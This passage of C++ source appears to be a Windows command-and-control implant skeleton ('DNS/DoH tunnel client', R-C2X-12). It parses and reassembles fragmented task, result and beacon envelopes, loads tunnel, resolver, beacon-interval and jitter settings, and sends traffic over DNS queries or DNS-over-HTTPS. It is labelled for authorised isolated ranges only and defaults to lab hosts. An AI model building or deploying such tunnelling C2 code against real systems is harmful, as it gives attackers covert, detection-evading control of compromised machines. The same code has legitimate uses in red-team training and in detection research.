    if (!e.sid.empty() && !is_hex16_lower(e.sid)) return fail(1, "E_ARG", "sid is not 16 lowercase hex chars");
    if (e.sid.empty() && e.type != "error") return fail(1, "E_ARG", "empty sid is only allowed in error envelopes");
    const Json* jtid = e.root.find("tid");
    if (!jtid || jtid->type != Json::STR) return fail(1, "E_ARG", "tid missing or not a string");
    e.tid = jtid->s;
    if (!e.tid.empty() && !is_hex16_lower(e.tid)) return fail(1, "E_ARG", "tid is not 16 lowercase hex chars");
    if (e.tid.empty() && (e.type == "task" || e.type == "result")) return fail(1, "E_ARG", "task/result requires non-empty tid");
    const Json* jseq = e.root.find("seq");
    const Json* jtotal = e.root.find("total");
    if (!jseq || jseq->type != Json::NUM || !jseq->is_int || !jtotal || jtotal->type != Json::NUM || !jtotal->is_int) {
        return fail(3, "E_FRAG", "seq/total missing or not integers");
    }
    if (jtotal->i < 1 || jtotal->i > kMaxEnvelopeFragments) return fail(3, "E_FRAG", "total out of range 1..1024");
    if (jseq->i < 0 || jseq->i >= jtotal->i) return fail(3, "E_FRAG", "seq out of range 0..total-1");
    e.seq = static_cast<int>(jseq->i);
    e.total = static_cast<int>(jtotal->i);
    const Json* jenc = e.root.find("enc");
    if (!jenc || jenc->type != Json::STR) return fail(1, "E_ARG", "enc missing or not a string");
    e.enc = jenc->s;
    if (e.enc != "utf8" && e.enc != "json" && e.enc != "b64") return fail(1, "E_ARG", "enc must be utf8, json or b64");
    const Json* jts = e.root.find("ts");
    if (!jts || jts->type != Json::NUM || !jts->is_int || jts->i < 0) return fail(1, "E_ARG", "ts missing or not a non-negative integer");
    e.ts = jts->i;
    const Json* jdata = e.root.find("data");
    if (!jdata) return fail(1, "E_ARG", "data missing");
    if (e.enc == "json") {
        if (e.total != 1) return fail(3, "E_FRAG", "enc=json must not be fragmented (total>1)");
    } else if (e.enc == "utf8" || e.enc == "b64") {
        if (jdata->type != Json::STR) return fail(1, "E_ARG", "utf8/b64 data must be a string");
    }
    e.data = jdata;
    const bool need_rc_err = (e.type == "result" || e.type == "error");
    if (need_rc_err) {
        const Json* jrc = e.root.find("rc");
        const Json* jerr = e.root.find("err");
        if (!jrc || jrc->type != Json::NUM || !jrc->is_int || jrc->i < 0 || jrc->i > 4) return fail(1, "E_ARG", "rc missing or not in 0..4");
        if (!jerr || jerr->type != Json::STR) return fail(1, "E_ARG", "err missing or not a string");
        e.rc = static_cast<int>(jrc->i);
        e.err = jerr->s;
        const int cls = short_code_rc(e.err);
        if (cls < 0) return fail(1, "E_ARG", "err is not a known short code");
        if (cls != e.rc) return fail(1, "E_ARG", "rc does not match err classification");
        if (e.type == "result" && e.rc == 0 && e.err != "E_OK") return fail(1, "E_ARG", "result rc=0 requires err=E_OK");
        if (e.type == "result" && e.rc != 0 && e.err == "E_OK") return fail(1, "E_ARG", "result rc!=0 cannot use E_OK");
        if (e.type == "error" && e.err == "E_OK") return fail(1, "E_ARG", "error envelope cannot use E_OK");
        e.has_rc = true;
    }
    return true;
}

// 取出单个信封分片的载荷字节（D03 §3.3）：utf8 取字符串 UTF-8 字节；b64 先规范解码；json 取紧凑序列化。
bool envelope_fragment_bytes(const Envelope& e, std::string& out, ErrInfo& ei) {
    out.clear();
    if (!e.data) {
        ei.rc = 1;
        ei.code = "E_ARG";
        ei.why = "data missing";
        return false;
    }
    if (e.enc == "utf8") {
        out = e.data->s;
        return true;
    }
    if (e.enc == "json") {
        out = dump_json_str(*e.data);
        return true;
    }
    if (e.enc == "b64") {
        if (!b64_std_decode_strict(e.data->s, out)) {
            ei.rc = 3;
            ei.code = "E_VERIFY";
            ei.why = "invalid base64 in b64 fragment";
            return false;
        }
        return true;
    }
    ei.rc = 1;
    ei.code = "E_ARG";
    ei.why = "unsupported enc";
    return false;
}

struct CompleteMessage {
    std::string type;
    std::string sid;
    std::string tid;
    std::string enc;
    std::string err;
    int rc = 0;
    int total = 1;
    std::string payload;  // 还原后的载荷字节：task/ack 的 data JSON 文本，或 error 的说明文本
};

// 按 D03 §5.2 重组：键为 (sid, tid)，按 seq 存片；乱序可收，重复 seq 同内容幂等、不同内容 E_FRAG；
// 头部冲突 E_FRAG；累计超 64 MiB E_FRAG；首片起 120 秒未齐由 sweep() 清理并记 E_TIMEOUT。
class Reassembler {
public:
    enum Status { kBuffered, kComplete, kError };

    Status feed(const Envelope& e, ErrInfo& ei, CompleteMessage* done, std::string& note) {
        note.clear();
        ei = ErrInfo();
        std::string frag;
        if (!envelope_fragment_bytes(e, frag, ei)) return kError;
        if (e.total == 1) {
            CompleteMessage m;
            m.type = e.type;
            m.sid = e.sid;
            m.tid = e.tid;
            m.enc = e.enc;
            m.err = e.err;
            m.rc = e.rc;
            m.total = 1;
            if (e.enc == "utf8" && e.type != "task" && e.type != "ack") {
                m.payload = e.data->s;
            } else {
                m.payload = frag;
            }
            if (e.type == "task" || e.type == "ack") {
                // json 单片的 data 已是紧凑 JSON 文本；utf8/b64 单片需由调用方按 JSON 解析。
            }
            if (done) *done = std::move(m);
            return kComplete;
        }
        if (e.enc == "json") {
            ei.rc = 3;
            ei.code = "E_FRAG";
            ei.why = "enc=json must not be fragmented";
            return kError;
        }
        const std::pair<std::string, std::string> key(e.sid, e.tid);
        auto it = bufs_.find(key);
        if (it == bufs_.end()) {
            Buf b;
            b.first_ms = steady_now_ms();
            b.type = e.type;
            b.enc = e.enc;
            b.total = e.total;
            b.frags.assign(static_cast<size_t>(e.total), std::string());
            b.have.assign(static_cast<size_t>(e.total), 0);
            b.bytes = 0;
            it = bufs_.emplace(key, std::move(b)).first;
        } else {
            Buf& b = it->second;
            if (b.type != e.type || b.enc != e.enc || b.total != e.total) {
                bufs_.erase(it);
                ei.rc = 3;
                ei.code = "E_FRAG";
                ei.why = "fragment header conflicts with first fragment";
                return kError;
            }
        }
        Buf& b = it->second;
        if (b.have[static_cast<size_t>(e.seq)]) {
            if (b.frags[static_cast<size_t>(e.seq)] == frag) {
                note = "duplicate fragment ignored";
                return kBuffered;  // 幂等重传
            }
            bufs_.erase(it);
            ei.rc = 3;
            ei.code = "E_FRAG";
            ei.why = "duplicate seq with different content";
            return kError;
        }
        b.frags[static_cast<size_t>(e.seq)] = frag;
        b.have[static_cast<size_t>(e.seq)] = 1;
        b.bytes += frag.size();
        if (b.bytes > static_cast<size_t>(kMaxReasmBytes)) {
            bufs_.erase(it);
            ei.rc = 3;
            ei.code = "E_FRAG";
            ei.why = "reassembled payload exceeds 64 MiB";
            return kError;
        }
        for (int i = 0; i < b.total; ++i) {
            if (!b.have[static_cast<size_t>(i)]) return kBuffered;
        }
        std::string full;
        full.reserve(static_cast<size_t>(b.bytes));
        for (int i = 0; i < b.total; ++i) full += b.frags[static_cast<size_t>(i)];
        const Buf copy = b;
        bufs_.erase(it);
        if (copy.enc == "utf8" && !utf8_valid(full)) {
            ei.rc = 3;
            ei.code = "E_VERIFY";
            ei.why = "reassembled utf8 payload is not valid UTF-8";
            return kError;
        }
        CompleteMessage m;
        m.type = copy.type;
        m.sid = e.sid;
        m.tid = e.tid;
        m.enc = copy.enc;
        m.err = e.err;
        m.rc = e.rc;
        m.total = copy.total;
        m.payload = full;
        if (done) *done = std::move(m);
        return kComplete;
    }

    // 清理超过 120 秒仍未收齐的缓冲；返回清理数量（D03：只清理并记日志，不单独回 409）。
    int sweep(long long now_ms, std::vector<std::pair<std::string, std::string>>& dropped) {
        int n = 0;
        for (auto it = bufs_.begin(); it != bufs_.end();) {
            if (now_ms - it->second.first_ms >= kReasmTimeoutMs) {
                dropped.emplace_back(it->first.first, it->first.second);
                it = bufs_.erase(it);
                ++n;
            } else {
                ++it;
            }
        }
        return n;
    }

    bool has_pending(const std::string& sid, const std::string& tid) const {
        return bufs_.count(std::make_pair(sid, tid)) > 0;
    }

private:
    struct Buf {
        long long first_ms = 0;
        std::string type;
        std::string enc;
        int total = 0;
        std::vector<std::string> frags;
        std::vector<unsigned char> have;
        size_t bytes = 0;
    };
    std::map<std::pair<std::string, std::string>, Buf> bufs_;
};

Json make_envelope_base(const char* type, const std::string& sid, const std::string& tid, int seq, int total,
                        const char* enc, long long ts) {
    Json o = Json::make_obj();
    o.set("v", Json::make_int(1));
    o.set("type", Json::make_str(type));
    o.set("sid", Json::make_str(sid));
    o.set("tid", Json::make_str(tid));
    o.set("seq", Json::make_int(seq));
    o.set("total", Json::make_int(total));
    o.set("enc", Json::make_str(enc));
    o.set("ts", Json::make_int(ts));
    return o;
}

// 构造 beacon 信封：D04 §10.1 / D03 §7.1，data 为轮询状态对象。
std::string make_beacon_json(const std::string& sid, long long ts) {
    Json o = make_envelope_base("beacon", sid, "", 0, 1, "json", ts);
    Json d = Json::make_obj();
    d.set("status", Json::make_str("idle"));
    d.set("load", Json::make_int(0));
    o.set("data", std::move(d));
    return dump_json_str(o);
}

std::string make_result_json(const std::string& sid, const std::string& tid, int rc, const std::string& err,
                             const std::string& text, long long ts) {
    Json o = make_envelope_base("result", sid, tid, 0, 1, "utf8", ts);
    o.set("rc", Json::make_int(rc));
    o.set("err", Json::make_str(err));
    o.set("data", Json::make_str(text));
    return dump_json_str(o);
}

std::string make_error_json(const std::string& sid, const std::string& tid, int rc, const std::string& err,
                            const std::string& text, long long ts) {
    Json o = make_envelope_base("error", sid, tid, 0, 1, "utf8", ts);
    o.set("rc", Json::make_int(rc));
    o.set("err", Json::make_str(err));
    o.set("data", Json::make_str(text));
    return dump_json_str(o);
}

// ---------------------------------------------------------------------------
// 九、配置：占位符四层合并（命令行 > 环境变量 > JSON > 编译宏）与校验
// ---------------------------------------------------------------------------
struct Config {
    std::string mode = "dns";          // dns | doh（本卡自检选项，不是占位符）
    std::string tunnel_domain;         // <TUNNEL_DOMAIN>
    std::string resolver_ip;           // <RESOLVER_IP>
    unsigned int chunk_size = 64;      // <CHUNK_SIZE>
    std::string doh_url;               // <DOH_URL>
    std::string doh_method = "post";   // post | get（本卡自检选项）
    unsigned int max_frame = 1048576;  // <MAX_FRAME>
    unsigned int beacon_interval = 60; // <BEACON_INTERVAL>
    int jitter = 20;                   // <JITTER>
    std::string log_level = "INFO";    // <LOG_LEVEL>
    std::string tls_ca;                // <TLS_CA>
    std::string tls_pin_sha256;        // <TLS_PIN_SHA256>
    std::string session_id;            // <SESSION_ID>
    int max_beacons = 0;               // 0=持续运行；N>0=完成 N 轮 beacon 后退出 0（自检选项）
};

struct RawVal {
    std::string v;
    std::string src;  // macro | json | env | cli
};

bool read_file_bytes(const std::string& path_utf8, std::string& out, size_t max_bytes, bool& too_large) {
    too_large = false;
    HANDLE h = CreateFileW(utf8_to_wide(path_utf8).c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz;
    if (!GetFileSizeEx(h, &sz)) {
        CloseHandle(h);
        return false;
    }
    if (sz.QuadPart < 0 || static_cast<unsigned long long>(sz.QuadPart) > static_cast<unsigned long long>(max_bytes)) {
        too_large = true;
        CloseHandle(h);
        return true;
    }
    out.resize(static_cast<size_t>(sz.QuadPart));
    size_t got = 0;
    while (got < out.size()) {
        DWORD n = 0;
        const DWORD want = static_cast<DWORD>(std::min<size_t>(out.size() - got, 1u << 20));
        if (!ReadFile(h, &out[got], want, &n, nullptr) || n == 0) break;
        got += n;
    }
    out.resize(got);
    CloseHandle(h);
    return true;
}

void print_usage() {
    std::fputs(
        "CSKF DNS/DoH 隧道客户端骨架（R-C2X-12）\n"
        "用法: DNSDoHTunnel.exe [选项]\n"
        "  --config <path>            JSON 配置文件，默认 ./cskf.json\n"
        "  --mode <dns|doh>           传统 DNS（DnsQuery_A）或 DoH（WinHTTP）\n"
        "  --tunnel-domain <host>     隧道后缀域名（<TUNNEL_DOMAIN>），默认 t.lab.test\n"
        "  --resolver-ip <ipv4>       靶场本地解析器 IPv4（<RESOLVER_IP>），默认 127.0.0.1\n"
        "  --chunk-size <1..128>      每个 QNAME 的原始信封字节数（<CHUNK_SIZE>），默认 64\n"
        "  --doh-url <https-url>      DoH 端点（<DOH_URL>），默认 https://127.0.0.1:8443/dns-query\n"
        "  --doh-method <post|get>    DoH 请求方法，默认 post；get 使用 ?dns=<base64url>\n"
        "  --max-frame <bytes>        单条信封 JSON 上限（<MAX_FRAME>），默认 1048576\n"
        "  --beacon-interval <sec>    轮询间隔秒（<BEACON_INTERVAL>），默认 60\n"
        "  --jitter <0..90>           间隔抖动百分比（<JITTER>），默认 20\n"
        "  --log-level <DEBUG|INFO|WARN|ERROR>  日志级别（<LOG_LEVEL>），默认 INFO\n"
        "  --tls-ca <path>            PEM 测试 CA（<TLS_CA>），默认 ./certs/ca.crt；DoH 必填其一\n"
        "  --tls-pin-sha256 <hex64>   服务端叶证书 DER 的 SHA-256（<TLS_PIN_SHA256>），可空\n"
        "  --session-id <hex16>       会话 ID（<SESSION_ID>），默认 a1b2c3d4e5f60718\n"
        "  --max-beacons <n>          完成 n 轮后退出 0，0 表示持续运行\n"
        "  --selftest                 运行离线自检（不联网）\n"
        "  --help                     显示本帮助\n"
        "日志为 JSON Lines，写到 stderr；不写磁盘日志文件。仅用于已授权隔离靶场。\n",
        stdout);
}

Config load_config(int argc, char** argv) {
    std::map<std::string, RawVal> raw;
    auto set_raw = [&](const std::string& k, const std::string& v, const std::string& src) {
        RawVal r;
        r.v = v;
        r.src = src;
        raw[k] = r;
    };
    set_raw("tunnel_domain", CSKF_TUNNEL_DOMAIN_DEFAULT, "macro");
    set_raw("resolver_ip", CSKF_RESOLVER_IP_DEFAULT, "macro");
    set_raw("chunk_size", std::to_string(CSKF_CHUNK_SIZE_DEFAULT), "macro");
    set_raw("doh_url", CSKF_DOH_URL_DEFAULT, "macro");
    set_raw("max_frame", std::to_string(CSKF_MAX_FRAME_DEFAULT), "macro");
    set_raw("beacon_interval", std::to_string(CSKF_BEACON_INTERVAL_DEFAULT), "macro");
    set_raw("jitter", std::to_string(CSKF_JITTER_DEFAULT), "macro");
    set_raw("log_level", CSKF_LOG_LEVEL_DEFAULT, "macro");
    set_raw("tls_ca", CSKF_TLS_CA_DEFAULT, "macro");
    set_raw("tls_pin_sha256", CSKF_TLS_PIN_SHA256_DEFAULT, "macro");
    set_raw("session_id", CSKF_SESSION_ID_DEFAULT, "macro");

    std::string cli_config;
    bool has_cli_config = false;
    std::map<std::string, std::string> extra;
    extra["mode"] = "dns";
    extra["doh_method"] = "post";
    extra["max_beacons"] = "0";
    for (int i = 1; i < argc; ++i) {
        const std::string a = argv[i];
        auto need = [&](const char* opt) -> std::string {
            if (i + 1 >= argc) fatal(1, "E_ARG", std::string("option ") + opt + " requires a value");
            return std::string(argv[++i]);
        };
        if (a == "--config") {
            cli_config = need("--config");
            has_cli_config = true;
        } else if (a == "--mode") {
            extra["mode"] = need("--mode");
        } else if (a == "--tunnel-domain") {
            set_raw("tunnel_domain", need("--tunnel-domain"), "cli");
        } else if (a == "--resolver-ip") {
            set_raw("resolver_ip", need("--resolver-ip"), "cli");
        } else if (a == "--chunk-size") {
            set_raw("chunk_size", need("--chunk-size"), "cli");
        } else if (a == "--doh-url") {
            set_raw("doh_url", need("--doh-url"), "cli");
        } else if (a == "--doh-method") {
            extra["doh_method"] = need("--doh-method");
        } else if (a == "--max-frame") {
            set_raw("max_frame", need("--max-frame"), "cli");
        } else if (a == "--beacon-interval") {
            set_raw("beacon_interval", need("--beacon-interval"), "cli");
        } else if (a == "--jitter") {
            set_raw("jitter", need("--jitter"), "cli");
        } else if (a == "--log-level") {
            set_raw("log_level", need("--log-level"), "cli");
        } else if (a == "--tls-ca") {
            set_raw("tls_ca", need("--tls-ca"), "cli");
        } else if (a == "--tls-pin-sha256") {
            set_raw("tls_pin_sha256", need("--tls-pin-sha256"), "cli");
        } else if (a == "--session-id") {
            set_raw("session_id", need("--session-id"), "cli");
        } else if (a == "--max-beacons") {
            extra["max_beacons"] = need("--max-beacons");
        } else {
            fatal(1, "E_ARG", "unknown option: " + a);
        }
    }

    std::string cfg_path;
    bool explicit_cfg = false;
    if (has_cli_config) {
        cfg_path = cli_config;
        explicit_cfg = true;
    } else {
        const char* ec = std::getenv("CSKF_CONFIG");
        if (ec && *ec) {
            cfg_path = ec;
            explicit_cfg = true;
        } else {
            cfg_path = CSKF_CONFIG_DEFAULT;
        }
    }
    std::string cfg_text;
    bool too_large = false;
    if (!read_file_bytes(cfg_path, cfg_text, kMaxConfigBytes, too_large)) {
        if (explicit_cfg) fatal(1, "E_ARG", "config file cannot be read: " + cfg_path);
    } else {
        if (too_large) fatal(3, "E_JSON", "config file exceeds 1 MiB");
        Json root;
        std::string jerr;
        if (!parse_json_object_strict(cfg_text, root, jerr)) fatal(3, "E_JSON", "config JSON invalid: " + jerr);
        const std::set<std::string> known_str = {"tunnel_domain", "resolver_ip", "doh_url", "log_level", "tls_ca",
                                                 "tls_pin_sha256", "session_id"};
        const std::set<std::string> known_num = {"chunk_size", "max_frame", "beacon_interval", "jitter"};
        size_t ignored = 0;
        for (const auto& kv : root.obj) {
            const std::string& k = kv.first;
            const Json& v = kv.second;
            if (known_str.count(k)) {
                if (v.type != Json::STR) fatal(3, "E_VERIFY", "config field '" + k + "' must be a string");
                set_raw(k, v.s, "json");
            } else if (known_num.count(k)) {
                if (v.type != Json::NUM || !v.is_int) fatal(3, "E_VERIFY", "config field '" + k + "' must be an integer");
                set_raw(k, std::to_string(v.i), "json");
            } else {
                ++ignored;
            }
        }
        if (ignored > 0) {
            log_event("WARN", "config.ignored_fields", 0, "ignored " + std::to_string(ignored) + " config fields not used by this card");
        }
    }

    static const char* const kEnvs[][2] = {
        {"CSKF_TUNNEL_DOMAIN", "tunnel_domain"}, {"CSKF_RESOLVER_IP", "resolver_ip"},
        {"CSKF_CHUNK_SIZE", "chunk_size"},       {"CSKF_DOH_URL", "doh_url"},
        {"CSKF_MAX_FRAME", "max_frame"},         {"CSKF_BEACON_INTERVAL", "beacon_interval"},
        {"CSKF_JITTER", "jitter"},               {"CSKF_LOG_LEVEL", "log_level"},
        {"CSKF_TLS_CA", "tls_ca"},               {"CSKF_TLS_PIN_SHA256", "tls_pin_sha256"},
        {"CSKF_SESSION_ID", "session_id"},
    };
    for (const auto& e : kEnvs) {
        const char* v = std::getenv(e[0]);
        if (v && *v) set_raw(e[1], v, "env");
    }

    Config cfg;
    auto raw_u32 = [&](const char* key, unsigned int lo, unsigned int hi) -> unsigned int {
        const RawVal& r = raw.at(key);
        unsigned int v = 0;
        if (!parse_u32(r.v, v)) {
            if (r.src == "env") fatal(3, "E_VERIFY", std::string("env for ") + key + " is not a decimal integer");
            fatal(1, "E_ARG", std::string("field ") + key + " is not a non-negative decimal integer");
        }
        if (v < lo || v > hi) {
            fatal(1, "E_ARG", std::string("field ") + key + " out of range [" + std::to_string(lo) + "," + std::to_string(hi) + "]");
        }
        return v;
    };

    cfg.mode = extra["mode"];
    if (cfg.mode != "dns" && cfg.mode != "doh") fatal(1, "E_ARG", "--mode must be dns or doh");
    cfg.doh_method = extra["doh_method"];
    if (cfg.doh_method != "post" && cfg.doh_method != "get") fatal(1, "E_ARG", "--doh-method must be post or get");

    cfg.tunnel_domain = raw.at("tunnel_domain").v;
    {
        std::string why;
        if (!valid_hostname_labels(cfg.tunnel_domain, false, why)) fatal(1, "E_ARG", "tunnel_domain invalid: " + why);
    }
    cfg.resolver_ip = raw.at("resolver_ip").v;
    {
        IN_ADDR a;
        if (InetPtonA(AF_INET, cfg.resolver_ip.c_str(), &a) != 1) fatal(1, "E_ARG", "resolver_ip must be an IPv4 literal");
    }
    cfg.chunk_size = raw_u32("chunk_size", 1, static_cast<unsigned int>(kMaxDnsChunkRaw));
    cfg.doh_url = raw.at("doh_url").v;
    {
        DohUrl u;
        std::string why;
        if (!parse_doh_url(cfg.doh_url, u, why)) fatal(1, "E_ARG", "doh_url invalid: " + why);
    }
    cfg.max_frame = raw_u32("max_frame", 1024, 4194304);
    cfg.beacon_interval = raw_u32("beacon_interval", 1, 86400);
    {
        const RawVal& r = raw.at("jitter");
        int v = 0;
        if (!parse_i32(r.v, v)) {
            if (r.src == "env") fatal(3, "E_VERIFY", "env for jitter is not a decimal integer");
            fatal(1, "E_ARG", "field jitter is not a decimal integer");
        }
        if (v < 0 || v > 90) fatal(1, "E_ARG", "jitter out of range [0,90]");
        cfg.jitter = v;
    }
    cfg.log_level = raw.at("log_level").v;
    if (level_rank(cfg.log_level) < 0) fatal(1, "E_ARG", "log_level must be DEBUG, INFO, WARN or ERROR");
    cfg.tls_ca = raw.at("tls_ca").v;
    if (cfg.tls_ca.size() > 260) fatal(1, "E_ARG", "tls_ca path exceeds 260 characters");
    cfg.tls_pin_sha256 = raw.at("tls_pin_sha256").v;
    if (!cfg.tls_pin_sha256.empty() && !is_hex64_lower(cfg.tls_pin_sha256)) {
        fatal(1, "E_ARG", "tls_pin_sha256 must be 64 lowercase hex chars or empty");
    }
    if (cfg.mode == "doh" && cfg.tls_ca.empty() && cfg.tls_pin_sha256.empty()) {
        fatal(1, "E_ARG", "doh mode requires tls_ca or tls_pin_sha256; refusing to skip certificate verification");
    }
    cfg.session_id = raw.at("session_id").v;
    if (!is_hex16_lower(cfg.session_id)) fatal(1, "E_ARG", "session_id must be 16 lowercase hex chars");
    {
        int v = 0;
        if (!parse_i32(extra["max_beacons"], v) || v < 0) fatal(1, "E_ARG", "--max-beacons must be a non-negative integer");
        cfg.max_beacons = v;
    }
    // 最坏情况（1023-1024.1023-1024 + 单块最大 Base32 长度 + 后缀）必须仍满足 253/255 限制，
    // 否则运行期才会发现某些块无法编码，提前按 E_ARG 拒绝配置。
    {
        std::string worst;
        const std::string probe(static_cast<size_t>(cfg.chunk_size), '\xA5');
        std::string why;
        if (!build_qname(cfg.tunnel_domain, 1023, 1024, 1023, 1024, probe, worst, why)) {
            fatal(1, "E_ARG", "tunnel_domain + chunk_size cannot fit DNS name limits: " + why);
        }
    }
    return cfg;
}

// ---------------------------------------------------------------------------
// 十、传输层：传统 DNS（DnsQuery_A）与 DoH（WinHTTP + TLS 校验）
// ---------------------------------------------------------------------------
bool resolver_is_configured(const std::string& resolver_ip, std::string& detail) {
    DWORD len = 0;
    DnsQueryConfig(DnsConfigDnsServerList, 0, nullptr, nullptr, nullptr, &len);
    if (len < sizeof(DWORD)) {
        detail = "DnsQueryConfig size query failed";
        return false;
    }
    std::vector<unsigned char> buf(len + 16, 0);
    DWORD got = static_cast<DWORD>(buf.size());
    const DNS_STATUS st = DnsQueryConfig(DnsConfigDnsServerList, 0, nullptr, nullptr, buf.data(), &got);
    if (st != 0 || got < sizeof(DWORD)) {
        detail = "DnsQueryConfig failed: " + std::to_string(st);
        return false;
    }
    DWORD count = 0;
    std::memcpy(&count, buf.data(), sizeof(DWORD));
    if (count > 64) count = 64;
    const DWORD want = static_cast<DWORD>(inet_addr(resolver_ip.c_str()));
    std::string list;
    for (DWORD i = 0; i < count; ++i) {
        if (sizeof(DWORD) + (i + 1) * sizeof(IP4_ADDRESS) > got) break;
        IP4_ADDRESS a = 0;
        std::memcpy(&a, buf.data() + sizeof(DWORD) + i * sizeof(IP4_ADDRESS), sizeof(a));
        IN_ADDR in;
        std::memcpy(&in, &a, sizeof(in));
        char ipbuf[32] = {0};
        const char* s = InetNtopA(AF_INET, &in, ipbuf, sizeof(ipbuf));
        if (!list.empty()) list += ",";
        list += (s ? s : "?");
        if (a == want || ntohl(a) == want) return true;
    }
    detail = "configured DNS servers: [" + list + "]";
    return false;
}

// 从 PEM 文件加载一个或多个证书到内存存储；只接受 -----BEGIN CERTIFICATE----- 块。
bool load_ca_store(const std::string& path, HCERTSTORE& store, std::string& why) {
    store = nullptr;
    bool too_large = false;
    std::string pem;
    if (!read_file_bytes(path, pem, kMaxConfigBytes, too_large) || too_large) {
        why = "cannot read TLS_CA file: " + path;
        return false;
    }
    HCERTSTORE mem = CertOpenStore(CERT_STORE_PROV_MEMORY, 0, 0, 0, nullptr);
    if (!mem) {
        why = "CertOpenStore(CERT_STORE_PROV_MEMORY) failed";
        return false;
    }
    size_t loaded = 0;
    size_t pos = 0;
    const std::string begin_mark = "-----BEGIN CERTIFICATE-----";
    const std::string end_mark = "-----END CERTIFICATE-----";
    for (;;) {
        const size_t b = pem.find(begin_mark, pos);
        if (b == std::string::npos) break;
        const size_t e = pem.find(end_mark, b + begin_mark.size());
        if (e == std::string::npos) break;
        std::string b64;
        for (size_t i = b + begin_mark.size(); i < e; ++i) {
            const unsigned char c = static_cast<unsigned char>(pem[i]);
            if (c == '\r' || c == '\n' || c == ' ' || c == '\t') continue;
            b64.push_back(static_cast<char>(c));
        }
        std::string der;
        if (!b64_std_decode_strict(b64, der) || der.empty()) {
            CertCloseStore(mem, 0);
            why = "TLS_CA contains an invalid base64 certificate block";
            return false;
        }
        if (!CertAddEncodedCertificateToStore(mem, X509_ASN_ENCODING | PKCS_7_ASN_ENCODING,
                                              reinterpret_cast<const BYTE*>(der.data()), static_cast<DWORD>(der.size()),
                                              CERT_STORE_ADD_ALWAYS, nullptr)) {
            CertCloseStore(mem, 0);
            why = "CertAddEncodedCertificateToStore failed";
            return false;
        }
        ++loaded;
        pos = e + end_mark.size();
    }
    if (loaded == 0) {
        CertCloseStore(mem, 0);
        why = "TLS_CA contains no PEM certificate block";
        return false;
    }
    store = mem;
    return true;
}

bool sha256_hex(const unsigned char* data, size_t len, std::string& out_hex) {
    out_hex.clear();
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCRYPT_HASH_HANDLE hHash = nullptr;
    unsigned char digest[32];
    bool ok = false;
    do {
        if (!NT_SUCCESS(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, nullptr, 0))) break;
        if (!NT_SUCCESS(BCryptCreateHash(hAlg, &hHash, nullptr, 0, nullptr, 0, 0))) break;
        if (!NT_SUCCESS(BCryptHashData(hHash, const_cast<PUCHAR>(data), static_cast<ULONG>(len), 0))) break;
        if (!NT_SUCCESS(BCryptFinishHash(hHash, digest, sizeof(digest), 0))) break;
        ok = true;
    } while (false);
    if (hHash) BCryptDestroyHash(hHash);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    if (!ok) return false;
    static const char* kHex = "0123456789abcdef";
    for (unsigned char c : digest) {
        out_hex.push_back(kHex[c >> 4]);
        out_hex.push_back(kHex[c & 0x0F]);
    }
    return true;
}

struct TlsMaterial {
    HCERTSTORE ca_store = nullptr;  // 从 <TLS_CA> 加载的独占信任锚；为空表示只做指纹固定
    std::string pin_hex;            // <TLS_PIN_SHA256>；为空表示只做 CA 链校验
    std::wstring host_w;            // DoH URL 主机名（宽字符），供 CERT_CHAIN_POLICY_SSL 校验
};

// 校验 WinHTTP 握手得到的服务端叶证书：
// 1) 配置了 <TLS_PIN_SHA256> 时计算叶证书 DER 的 SHA-256 并恒定时间比较；
// 2) 配置了 <TLS_CA> 时以独占信任锚重建证书链并按 CERT_CHAIN_POLICY_SSL 校验证书链、有效期与主机名。
// 两项都配置时必须同时通过（D04 §9.3）；任一失败返回 false，调用方按 E_VERIFY 处理。
bool verify_server_cert(HINTERNET hRequest, const TlsMaterial& tm, std::string& why) {
    PCCERT_CONTEXT cert = nullptr;
    DWORD len = sizeof(cert);
    if (!WinHttpQueryOption(hRequest, WINHTTP_OPTION_SERVER_CERT_CONTEXT, &cert, &len) || !cert) {
        why = "WinHttpQueryOption(SERVER_CERT_CONTEXT) failed: " + std::to_string(GetLastError());
        return false;
    }
    bool ok = true;
    if (!tm.pin_hex.empty()) {
        std::string got;
        if (!sha256_hex(cert->pbCertEncoded, cert->cbCertEncoded, got)) {
            why = "SHA-256 of server certificate failed";
            ok = false;
        } else if (!constant_time_equal(got, tm.pin_hex)) {
            why = "server certificate SHA-256 pin mismatch (got " + got.substr(0, 12) + "...)";
            ok = false;
        }
    }
    if (ok && tm.ca_store) {
        CERT_CHAIN_ENGINE_CONFIG ec;
        std::memset(&ec, 0, sizeof(ec));
        ec.cbSize = sizeof(ec);
        ec.hExclusiveRoot = tm.ca_store;
        ec.dwFlags = CERT_CHAIN_CACHE_ONLY_URL_RETRIEVAL;  // 不联网抓 AIA/CRL，只用 <TLS_CA> 作为锚
        HCERTCHAINENGINE engine = nullptr;
        if (!CertCreateCertificateChainEngine(&ec, &engine)) {
            why = "CertCreateCertificateChainEngine failed: " + std::to_string(GetLastError());
            ok = false;
        } else {
            CERT_CHAIN_PARA para;
            std::memset(&para, 0, sizeof(para));
            para.cbSize = sizeof(para);
            PCCERT_CHAIN_CONTEXT chain = nullptr;
            if (!CertGetCertificateChain(engine, cert, nullptr, nullptr, &para, 0, nullptr, &chain) || !chain) {
                why = "CertGetCertificateChain failed: " + std::to_string(GetLastError());
                ok = false;
            } else {
                SSL_EXTRA_CERT_CHAIN_POLICY_PARA ssl;
                std::memset(&ssl, 0, sizeof(ssl));
                ssl.cbStruct = sizeof(ssl);
                ssl.dwAuthType = AUTHTYPE_SERVER;
                ssl.fdwChecks = 0;
                ssl.pwszServerName = const_cast<LPWSTR>(tm.host_w.c_str());
                CERT_CHAIN_POLICY_PARA cp;
                std::memset(&cp, 0, sizeof(cp));
                cp.cbSize = sizeof(cp);
                cp.dwFlags = 0;
                cp.pvExtraPolicyPara = &ssl;
                CERT_CHAIN_POLICY_STATUS cs;
                std::memset(&cs, 0, sizeof(cs));
                cs.cbSize = sizeof(cs);
                const BOOL checked = CertVerifyCertificateChainPolicy(CERT_CHAIN_POLICY_SSL, chain, &cp, &cs);
                if (!checked || cs.dwError != 0) {
                    char buf[64];
                    std::snprintf(buf, sizeof(buf), "0x%08lx", static_cast<unsigned long>(cs.dwError));
